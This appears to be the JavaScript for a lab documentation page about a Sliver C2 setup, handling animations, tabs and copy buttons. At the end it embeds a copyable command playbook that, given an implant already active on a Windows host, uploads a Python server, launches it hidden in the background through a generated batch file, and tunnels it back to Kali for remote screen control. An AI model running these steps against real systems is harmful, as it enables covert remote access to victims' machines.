document.addEventListener("DOMContentLoaded", () => {
  // 1. Inicializar ícones Lucide
  lucide.createIcons();

  // 2. Registrar GSAP ScrollTrigger
  gsap.registerPlugin(ScrollTrigger);

  // 3. Animação de Entrada da Hero Section
  gsap.from(".gs-hero", {
    y: 24,
    opacity: 0,
    duration: 0.75,
    stagger: 0.12,
    ease: "power3.out",
  });

  // 4. Animação Contínua do Pacote no Túnel C2
  function animatePacket() {
    const isMobile = window.innerWidth <= 768;
    const packet = document.querySelector(".packet");
    if (!packet) return;

    gsap.killTweensOf(packet);
    gsap.set(packet, {
      x: 0,
      y: 0,
      left: isMobile ? "50%" : "0%",
      top: isMobile ? "0%" : "50%",
      xPercent: -50,
      yPercent: -50,
    });

    if (isMobile) {
      gsap.to(packet, {
        top: "100%",
        duration: 1.8,
        repeat: -1,
        yoyo: true,
        ease: "power1.inOut",
      });
    } else {
      gsap.to(packet, {
        left: "100%",
        duration: 2.2,
        repeat: -1,
        yoyo: true,
        ease: "power1.inOut",
      });
    }
  }
  animatePacket();
  window.addEventListener("resize", animatePacket);

  // 5. Barra de Progresso de Scroll
  gsap.to("#scrollProgress", {
    width: "100%",
    ease: "none",
    scrollTrigger: {
      trigger: document.body,
      start: "top top",
      end: "bottom bottom",
      scrub: 0.2,
    },
  });

  // 6. Animação ScrollTrigger para Seções
  gsap.utils.toArray(".gs-reveal").forEach((section) => {
    gsap.from(section, {
      y: 28,
      opacity: 0,
      duration: 0.65,
      ease: "power2.out",
      scrollTrigger: {
        trigger: section,
        start: "top 85%",
        toggleActions: "play none none none",
      },
    });
  });

  // 7. Animação Sequencial da Timeline
  gsap.utils.toArray(".gs-step").forEach((step) => {
    gsap.from(step, {
      x: -20,
      opacity: 0,
      duration: 0.55,
      ease: "power2.out",
      scrollTrigger: {
        trigger: step,
        start: "top 88%",
        toggleActions: "play none none none",
      },
    });
  });

  // 8. Controle de Abas de Código-Fonte
  const tabBtns = document.querySelectorAll(".tab-btn");
  const tabPanels = document.querySelectorAll(".tab-panel");

  tabBtns.forEach((btn) => {
    btn.addEventListener("click", () => {
      const targetId = btn.getAttribute("data-tab");

      tabBtns.forEach((b) => b.classList.remove("active"));
      tabPanels.forEach((p) => p.classList.remove("active"));

      btn.classList.add("active");
      document.getElementById(targetId).classList.add("active");
    });
  });

  // 9. Menu Mobile Toggle
  const menuToggle = document.getElementById("menuToggle");
  const navLinks = document.getElementById("navLinks");

  menuToggle.addEventListener("click", () => {
    navLinks.classList.toggle("active");
  });

  navLinks.querySelectorAll("a").forEach((link) => {
    link.addEventListener("click", () => navLinks.classList.remove("active"));
  });

  // 10. Toast Notification Não-Intrusiva
  function showToast(message) {
    const container = document.getElementById("toastContainer");
    const toast = document.createElement("div");
    toast.className = "toast";
    toast.innerHTML = `<i data-lucide="check"></i><span>${message}</span>`;
    container.appendChild(toast);
    lucide.createIcons({ root: toast });

    setTimeout(() => {
      gsap.to(toast, {
        opacity: 0,
        y: 10,
        duration: 0.25,
        onComplete: () => toast.remove(),
      });
    }, 2400);
  }

  // 11. Cópia de Comandos e Blocos de Código-Fonte
  document
    .querySelectorAll("[data-copy], [data-copy-target]")
    .forEach((btn) => {
      btn.addEventListener("click", async () => {
        let textToCopy = "";

        if (btn.hasAttribute("data-copy-target")) {
          const targetEl = document.getElementById(
            btn.getAttribute("data-copy-target")
          );
          textToCopy = targetEl ? targetEl.textContent : "";
        } else {
          textToCopy = btn.getAttribute("data-copy");
        }

        try {
          await navigator.clipboard.writeText(textToCopy);

          if (btn.classList.contains("copy-btn")) {
            const span = btn.querySelector("span");
            const originalText = span.textContent;
            btn.classList.add("copied");
            span.textContent = "Copiado!";

            setTimeout(() => {
              btn.classList.remove("copied");
              span.textContent = originalText;
            }, 1800);
          }

          showToast("Copiado para a área de transferência");
        } catch (err) {
          showToast("Erro ao copiar conteúdo");
        }
      });
    });

  // 12. Botão "Copiar Playbook de Comandos" na Hero
  const copyAllBtn = document.getElementById("copyAllBtn");
  copyAllBtn.addEventListener("click", async () => {
    const playbook = [
      "# Pré-condição: agent.exe ativo em C:\\Users\\Sonic\\Downloads\\agent.exe",
      "",
      "# 1. Dependências Alvo (Windows)",
      "python.exe -m pip install Pillow mss pyautogui",
      "",
      "# 2. Dependências Atacante (Kali)",
      "pip install opencv-python numpy",
      "",
      "# 3. Sliver - Upload do servidor (salvo previamente em /tmp/server.py)",
      "upload -o /tmp/server.py C:\\Users\\Sonic\\Downloads\\server.py",
      "",
      "# 4. Sliver - Gerar start.bat desacoplado",
      'execute -o cmd /c "echo @echo off > C:\\Users\\Sonic\\Downloads\\start.bat & echo start /b C:\\Users\\Sonic\\AppData\\Local\\Programs\\Python\\Python313\\pythonw.exe C:\\Users\\Sonic\\Downloads\\server.py >> C:\\Users\\Sonic\\Downloads\\start.bat"',
      "",
      "# 5. Sliver - Executar em background",
      'execute -o cmd /c "C:\\Users\\Sonic\\Downloads\\start.bat"',
      "",
      "# 6. Sliver - Túnel Port Forward",
      "portfwd add --remote 127.0.0.1:4444 --bind 127.0.0.1:4444",
      "",
      "# 7. Kali - Criar e rodar executar.sh (venv + bypass X11)",
      'cat << "EOF" > ~/Documentos/Projetos/Doc_Lab_c2/scripts/executar.sh',
      "#!/bin/bash",
      "cd ~/Documentos/Projetos/Doc_Lab_c2/scripts/",
      "source venv/bin/activate",
      "export QT_QPA_PLATFORM=xcb",
      "python3 cliente.py",
      "EOF",
      "chmod +x ~/Documentos/Projetos/Doc_Lab_c2/scripts/executar.sh",
      "~/Documentos/Projetos/Doc_Lab_c2/scripts/executar.sh",
    ].join("\n");

    try {
      await navigator.clipboard.writeText(playbook);
      showToast("Playbook completo copiado!");
    } catch (err) {
      showToast("Falha ao copiar playbook");
    }
  });
});
